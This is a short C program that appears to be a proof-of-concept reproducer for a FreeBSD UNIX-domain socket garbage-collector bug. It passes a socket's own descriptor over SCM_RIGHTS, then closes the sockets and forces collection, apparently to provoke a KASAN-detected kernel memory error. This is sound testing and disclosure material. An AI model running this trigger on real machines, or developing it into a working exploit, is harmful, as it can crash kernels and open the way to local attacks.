#include <sys/types.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/sysctl.h>
#include <sys/un.h>

#include <err.h>
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

static void
send_fd(int sock, int fd)
{
	char byte = 'X';
	struct iovec iov = {
		.iov_base = &byte,
		.iov_len = sizeof(byte),
	};
	union {
		struct cmsghdr hdr;
		unsigned char buf[CMSG_SPACE(sizeof(int))];
	} control;
	struct msghdr msg;
	struct cmsghdr *cmsg;

	memset(&control, 0, sizeof(control));
	memset(&msg, 0, sizeof(msg));
	msg.msg_iov = &iov;
	msg.msg_iovlen = 1;
	msg.msg_control = control.buf;
	msg.msg_controllen = sizeof(control.buf);

	cmsg = CMSG_FIRSTHDR(&msg);
	cmsg->cmsg_level = SOL_SOCKET;
	cmsg->cmsg_type = SCM_RIGHTS;
	cmsg->cmsg_len = CMSG_LEN(sizeof(fd));
	memcpy(CMSG_DATA(cmsg), &fd, sizeof(fd));

	if (sendmsg(sock, &msg, 0) != (ssize_t)sizeof(byte))
		err(1, "sendmsg(SCM_RIGHTS)");
}

static int
netlocal(const char *leaf)
{
	char name[64];
	size_t len = sizeof(int);
	int value;

	if (snprintf(name, sizeof(name), "net.local.%s", leaf) >=
	    (int)sizeof(name))
		errx(1, "sysctl name truncated");
	if (sysctlbyname(name, &value, &len, NULL, 0) == -1)
		err(1, "sysctlbyname(%s)", name);
	return (value);
}

static void
wait_for_gc(int start)
{
	int fd, i;

	for (i = 0; i < 4000; i++) {
		fd = socket(AF_UNIX, SOCK_DGRAM, 0);
		if (fd == -1)
			err(1, "socket while kicking GC");
		if (close(fd) == -1)
			err(1, "close while kicking GC");
		if (netlocal("taskcount") >= start + 1)
			return;
		usleep(2000);
	}
	errx(1, "UNIX-domain garbage collector did not run");
}

int
main(void)
{
	struct sockaddr_un sun;
	char byte;
	char path[sizeof(sun.sun_path)];
	int filler, receiver, sender, passed, taskcount;

	if (snprintf(path, sizeof(path), "/tmp/cve-127759.%ld.sock",
	    (long)getpid()) >= (int)sizeof(path))
		errx(1, "socket path truncated");

	receiver = socket(AF_UNIX, SOCK_DGRAM, 0);
	sender = socket(AF_UNIX, SOCK_DGRAM, 0);
	filler = socket(AF_UNIX, SOCK_DGRAM, 0);
	passed = open("/dev/null", O_RDONLY);
	if (receiver == -1 || sender == -1 || filler == -1 || passed == -1)
		err(1, "initial descriptor setup");

	memset(&sun, 0, sizeof(sun));
	sun.sun_family = AF_UNIX;
	strlcpy(sun.sun_path, path, sizeof(sun.sun_path));
	unlink(path);
	if (bind(receiver, (struct sockaddr *)&sun, sizeof(sun)) == -1)
		err(1, "bind(%s)", path);
	if (connect(sender, (struct sockaddr *)&sun, sizeof(sun)) == -1)
		err(1, "connect(%s)", path);

	send_fd(sender, receiver);
	send_fd(sender, passed);

	if (recv(receiver, &byte, sizeof(byte), MSG_PEEK) != sizeof(byte))
		err(1, "recv(MSG_PEEK)");

	byte = 'F';
	if (sendto(filler, &byte, sizeof(byte), 0, (struct sockaddr *)&sun,
	    sizeof(sun)) != sizeof(byte))
		err(1, "sendto(filler)");

	if (close(sender) == -1)
		err(1, "close(sender)");
	close(passed);
	close(filler);

	taskcount = netlocal("taskcount");
	if (close(receiver) == -1)
		err(1, "close(receiver)");
	unlink(path);

	wait_for_gc(taskcount);
	errx(2, "no KASAN report");
}
